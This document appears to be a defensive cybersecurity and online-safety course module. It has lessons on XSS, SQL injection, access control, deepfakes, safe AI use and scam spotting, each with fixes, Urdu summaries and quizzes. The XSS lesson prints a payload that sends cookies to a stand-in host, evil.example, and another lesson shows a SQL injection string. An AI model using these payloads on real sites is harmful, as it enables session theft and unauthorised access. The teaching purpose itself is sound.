---
module: World 6 · Shield Station
position: 6
summary: How attacks actually work, so you can build things that do not fall over, and stay safe yourself.
outcomes:
  - Explain the three most common web attacks and the one line that stops each
  - Spot a phishing message and a fake video before acting on it
  - Keep your own accounts and keys safe with habits that scale
  - Use AI tools without handing over things you should not
---

# Session 31 · How Hacking Actually Works
summary: Not hoodies and green text. Trusting input, and what happens when you do.
minutes: 14

Almost every real attack comes from the same mistake: **a program trusted something it should not have trusted**.

Learn the pattern and the specific attacks become obvious.

## Attack 1: cross site scripting, or XSS

Someone types this into a comment box:

~~~text
<img src=x onerror="fetch('https://evil.example/steal?c='+document.cookie)">
~~~

If your page builds HTML by gluing strings together, that text becomes real HTML for everyone who loads the page, and their session cookie goes to the attacker.

**The fix, in one line:** use `textContent`, not `innerHTML`, for anything a person typed. Frameworks like React do this for you by default, which is why our classroom app renders every piece of student Markdown through a renderer that drops raw HTML entirely.

**The second fix:** mark your session cookie `HttpOnly`, so even if a script does run, it cannot read the cookie.

## Attack 2: SQL injection

The login query is built by gluing text:

~~~js
db.query("select * from users where email = '" + email + "'");
~~~

Someone types an email of `' or '1'='1`. The query becomes a condition that is always true, and the door opens.

**The fix, in one line:** parameterised queries.

~~~js
db.query("select * from users where email = $1", [email]);
~~~

The value is sent separately from the command. It can never become part of the command, whatever is in it.

## Attack 3: broken access control

The most common serious bug in real applications, and the least dramatic.

~~~text
/api/submissions/1042      your own work
/api/submissions/1043      change one digit
~~~

If the server returns 1043 without checking who is asking, every student can read every other student's work. No skill required. Just an increment.

**The fix:** check on the server, on every request, that this person may see this specific row. Not "is signed in". "May see this row."

## The pattern

| Attack | What was trusted | The fix |
|---|---|---|
| XSS | User text put into HTML | textContent, never innerHTML |
| SQL injection | User text put into a query | Parameterised queries |
| Broken access control | The id in the URL | Check permission per request |

Every one is the same shape. Input came from outside, and the program treated it as if it came from inside.

## Defence in depth

Do not rely on one wall. Our classroom app has several, and each one assumes the others might fail:

- The database refuses rows you should not see, even if the app asks for them
- Every write re-checks your role on the server, ignoring anything the browser claims
- Uploaded files are checked by reading their actual bytes, not by trusting the file name
- Security headers stop the app being framed by another site

## Your turn

Take your own guestbook from Session 27 and attack it.

1. Type `<img src=x onerror="alert(1)">` into the message box. Does an alert appear?
2. If it does, fix it with textContent and try again
3. Look at any project you have where the URL contains an id, and write down what would happen if someone changed that id by hand
4. Write one sentence for each of the three attacks, in your own words

## Urdu

زیادہ تر حملے ایک ہی غلطی سے شروع ہوتے ہیں: پروگرام نے باہر سے آئی ہوئی چیز پر بھروسہ کر لیا۔

XSS کا علاج textContent ہے، SQL injection کا علاج parameterised query ہے، اور access control کا علاج ہر request پر سرور پر اجازت چیک کرنا ہے۔

ایک دیوار پر بھروسہ نہ کریں۔ کئی تہیں رکھیں تاکہ ایک ناکام ہو تو دوسری بچا لے۔

## Quiz
### What is the single idea behind most web attacks?
- [x] The program trusted input that came from outside it
- [ ] The attacker guessed a password
- [ ] The server was too slow
> Once you see input as untrusted by default, XSS, injection and access control bugs all look like the same mistake.

### Which one line stops most XSS?
- [x] Use textContent instead of innerHTML for anything a user typed
- [ ] Serve the page over HTTPS so nothing can be changed in transit
- [ ] Validate every form field before letting the user submit it
> HTTPS protects data in transit. It does nothing about text that becomes code once it arrives.

### A student changes the id in `/api/submissions/1042` to 1043 and sees someone else's work. What is the bug called?
- [x] Broken access control
- [ ] SQL injection
- [ ] Cross site scripting
> The server checked that you are signed in but not that this row is yours. It is the most common serious bug in real apps.

# Session 32 · Digital Footprint, Deepfakes and Safe AI
summary: What you leave behind online, what you can no longer trust your eyes about, and how to use AI without giving things away.
minutes: 14

## Your digital footprint

Everything you post leaves a trail, and the trail outlives the mood you posted it in.

Two kinds:

- **What you post.** Photos, comments, opinions. Deleting rarely deletes: screenshots exist, and archives exist.
- **What is collected.** Which sites you visit, when, from where, on what device. You did not choose to publish this, but it is recorded.

A useful test before posting anything: **would I be comfortable if this appeared on a screen behind me at a job interview in five years?** Not because you should be afraid. Because the internet has no forgetting.

## Practical things worth doing this week

- Search your own name and see what comes up
- Check your privacy settings on the one app you use most
- Turn on two factor authentication on your email, because your email can reset everything else
- Use a password manager, so one leaked site does not unlock the rest of your life

## Deepfakes

Video and audio of real people saying things they never said is now cheap and quick to make. Assume anything can be faked.

Signs in a video worth looking for: hands and teeth that change shape, hair edges that blur, lighting on the face that does not match the room, blinking that is too regular or absent, and lips slightly out of step with the sound.

But these signs are temporary. Tools get better every month. So the durable defence is not your eyes:

**Check the source, not the video.** Who first posted it? Do other outlets have the same footage from a different angle? Does the person's own account confirm it? An emotionally shocking clip from an account you have never heard of deserves zero trust until it is confirmed elsewhere.

**Watch for urgency.** "Send money now", "your account will be deleted today", "do not tell anyone". Urgency exists to stop you checking.

## The voice scam that is happening now

Someone receives a call in a family member's voice, upset, asking for money urgently. The voice is cloned from a few seconds of public audio.

Agree a family code word today. A word that only your family knows, asked for on any urgent call about money. It costs nothing and it works.

## Using AI safely

AI tools are genuinely useful. A few rules keep them from costing you.

**Do not paste secrets.** API keys, passwords, other people's personal data, your identity documents. Once pasted, assume it is stored.

**Verify anything factual.** Models produce confident, well written, wrong answers. For anything that matters, check a real source. A model saying something in a smooth voice is not evidence.

**Keep your name on your work.** Using AI to explain a concept teaches you. Using it to produce work you cannot explain teaches you nothing and will be obvious in your demo, where someone asks how it works.

In this course: use AI to understand, not to hand in. If you cannot explain your own line of code, it is not your code yet.

## Your turn

1. Search your own name and write down what a stranger would learn about you in two minutes
2. Turn on two factor authentication on one important account and note what changed
3. Find one video online that you cannot verify from a second source, and write down what would make you believe it
4. Agree a family code word with your family and tell us you did, not what it is

## Urdu

آن لائن جو کچھ آپ چھوڑتے ہیں وہ باقی رہ جاتا ہے، اس لیے پوسٹ کرنے سے پہلے سوچ لیں۔

ویڈیو اور آواز اب آسانی سے نقلی بنائی جا سکتی ہے۔ ویڈیو کو نہیں، ذریعے کو پرکھیں، اور جلدی مچانے والے پیغام پر ضرور رکیں۔

گھر والوں کے ساتھ ایک خفیہ لفظ طے کریں تاکہ آواز والی جعل سازی پکڑی جا سکے۔

AI میں راز کبھی paste نہ کریں، اور اہم معلومات ہمیشہ کسی اصلی ذریعے سے تصدیق کریں۔

## Quiz
### What is the most reliable way to judge a shocking video?
- [x] Check who first posted it and whether other sources have it
- [ ] Look closely at the hands and teeth
- [ ] Trust it if the quality is high
> Visual tells keep getting weaker as tools improve. Provenance is the defence that lasts.

### Which of these should never be pasted into an AI chat?
- [x] An API key
- [x] Someone else's personal details
- [ ] A question about how loops work
- [ ] A piece of your own code you want explained
> Assume anything you paste is stored. Secrets and other people's data are not yours to risk.

### Why agree a family code word?
- [x] A cloned voice cannot know a word that was never said online
- [ ] It proves the call came from a number you already know
- [ ] Banks require one before they will reverse a transfer
> Voice cloning defeats recognition. A shared secret defeats voice cloning.

# Session 33 · Lab, Scam Spotting Tournament
summary: Practise judging real looking messages, fast, in teams.
minutes: 12

You cannot learn this from a list of warnings. You learn it by judging messages under time pressure and getting it wrong in a room where it is safe to be wrong.

## The format

Teams of two or three. You see a message on screen for 45 seconds. You decide: **real or scam**, and write down the one signal that decided it for you.

Points: 2 for the right answer with the right signal. 1 for the right answer with a vague reason. 0 for guessing right.

That scoring is deliberate. The goal is not to be lucky. The goal is to know why.

## The signals worth learning

**Urgency.** Real organisations do not give you four hours to keep your own account.

**The exact sender.** Not the display name, the address itself. `security@paypa1.com` is not PayPal. Look at the characters one at a time.

**Where the link really goes.** Hover over it, or long press on a phone, and read the real destination. The text of a link can say anything.

**What is being asked for.** No real bank, school or employer asks for your password, a one time code, or a photo of your card. None. Ever.

**Slightly wrong details.** Generic greetings, odd spacing, an unusual mix of formal and casual language, a logo that is a little low resolution.

**The unexpected attachment.** An invoice you were not expecting, a CV for a job you did not advertise, a receipt for something you did not buy.

## Rounds

1. **Email round.** Bank warnings, university notices, delivery messages
2. **SMS round.** Short, urgent, with a link
3. **Social round.** A friend's account asking for a favour
4. **Voice round.** A transcript of an urgent call from a relative
5. **AI round.** A message that is well written, has no spelling mistakes at all, and is still a scam

Round 5 is the point of the whole class. The old advice was "look for bad spelling". That advice is dead. Scam messages now read perfectly. Everything else on this list still works.

## What to do when you are not sure

Never act inside the message. Close it. Go to the organisation yourself: type the address you know, or use the number on the back of your card, or ring the person on the number you already had. If it was real, nothing is lost by taking two minutes.

## Your turn

1. Find one real message in your own inbox or messages that you now think is suspicious, and write down three signals
2. Write a scam message yourself, aimed at a student in this class, using everything you learned. We will read them out and judge them. Understanding how the persuasion works is what makes it stop working on you.
3. Teach one person at home the "close it and go there yourself" rule

## Urdu

اسکام پہچاننا مشق سے آتا ہے، صرف فہرست یاد کرنے سے نہیں۔

سب سے اہم اشارے: جلدی مچانا، بھیجنے والے کا اصل پتہ، لنک کی اصل منزل، اور یہ کہ کیا مانگا جا رہا ہے۔

یاد رکھیں، آج کل اسکام پیغام میں املا کی غلطی نہیں ہوتی۔ اس لیے باقی اشاروں پر بھروسہ کریں۔

شک ہو تو پیغام بند کریں اور خود اصل ویب سائٹ یا نمبر پر جا کر تصدیق کریں۔

## Quiz
### Why is "look for spelling mistakes" no longer good advice?
- [x] Scam messages are now written cleanly, often with AI help
- [ ] Spelling was never a signal
- [ ] Email clients fix spelling automatically
> The other signals still hold: urgency, the real sender address, the real link destination, and what is being asked for.

### A message from your bank asks you to confirm a one time code. What do you do?
- [x] Ignore it and contact the bank using a number you already trust
- [ ] Send the code, since the message came from the bank
- [ ] Reply asking them to confirm who they are
> No real organisation asks for a one time code. That code is the last thing standing between an attacker and your account.

### What is the safest habit when a message might be real?
- [x] Close it and go to the site or person yourself, through a route you already trust
- [ ] Click the link but do not enter anything
- [ ] Forward it to a friend for a second opinion
> Never act inside the message. Taking your own route costs two minutes and removes the whole risk.

# Project · Make something safer
summary: Find a real weakness in your own work, fix it, and prove the fix.
xp: 80

Pick one project you have already built this term. Then do all four:

1. **Attack it.** Try at least three of: HTML in a text field, a very long input, a changed id in the URL, an empty or missing value, a value of the wrong type. Write down what happened each time.
2. **Fix what you found.** Show the code before and after, and say in one line why the fix works.
3. **Write a short threat list.** For your project, list three things an unfriendly user could try, and what stops each one now.
4. **Safety at home.** Write one paragraph about a change you made to your own online safety this week and what made you pick it.

You are not expected to build a fortress. You are expected to look at your own work the way an attacker would, which is a habit, not a skill you finish learning.
